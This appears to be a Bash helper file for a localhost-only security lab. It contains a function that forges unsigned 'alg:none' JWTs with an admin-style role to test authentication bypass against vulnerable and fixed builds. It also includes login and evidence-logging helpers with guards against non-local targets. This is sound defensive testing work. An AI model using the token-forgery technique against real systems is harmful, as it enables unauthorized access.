#!/usr/bin/env bash
# Utilidades comunes para los PoC. TODO corre SOLO contra localhost.
set -uo pipefail

# Mapa modo -> URL base. Rechaza cualquier objetivo que no sea localhost.
base_url() {
  case "${1:-}" in
    vulnerable) echo "http://127.0.0.1:4000" ;;
    fixed)      echo "http://127.0.0.1:4001" ;;
    *) echo "Uso: $0 <vulnerable|fixed>" >&2; exit 2 ;;
  esac
}

# Guardia de seguridad: ninguna URL del lab puede apuntar fuera de localhost.
assert_localhost() {
  case "$1" in
    http://127.0.0.1:*|http://localhost:*) : ;;
    *) echo "ABORT: objetivo no-local: $1" >&2; exit 3 ;;
  esac
}

TARGET="${1:-}"
BASE="$(base_url "$TARGET")"
assert_localhost "$BASE"

b64url() { node -e "process.stdout.write(Buffer.from(process.argv[1]).toString('base64url'))" "$1"; }

# Token JWT forjado con alg:none (sin firma).
forge_none_jwt() { # <sub> <role>
  local h b
  h="$(b64url '{"alg":"none","typ":"JWT"}')"
  b="$(b64url "{\"sub\":\"$1\",\"role\":\"$2\",\"email\":\"attacker@evil\"}")"
  echo "${h}.${b}."
}

# Login y extrae el token.
login_token() { # <base> <email> <password>
  curl -s -X POST "$1/api/auth/login" -H 'Content-Type: application/json' \
    --data-binary "{\"email\":\"$2\",\"password\":\"$3\"}" \
    | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{try{console.log(JSON.parse(s).token||'')}catch{console.log('')}})"
}

# Registra evidencia cruda si EVIDENCE_DIR esta definido. Redacta la FIRMA de
# los JWT (deja header.payload, que es la prueba) para no guardar tokens
# completos en el repo (evita falsos positivos de Gitleaks sobre el laboratorio).
record() { # <titulo> <contenido>
  [ -n "${EVIDENCE_DIR:-}" ] || return 0
  local f="${EVIDENCE_DIR}/${POC_ID}-${TARGET}.txt"
  local safe
  safe="$(printf '%s' "$2" | sed -E 's/eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+(\.[A-Za-z0-9_-]*)?/[JWT-redactado]/g')"
  { echo "### $1"; echo "$safe"; echo; } >> "$f"
}

pass() { echo "PASS [$POC_ID/$TARGET] $1"; exit 0; }
fail() { echo "FAIL [$POC_ID/$TARGET] $1"; exit 1; }
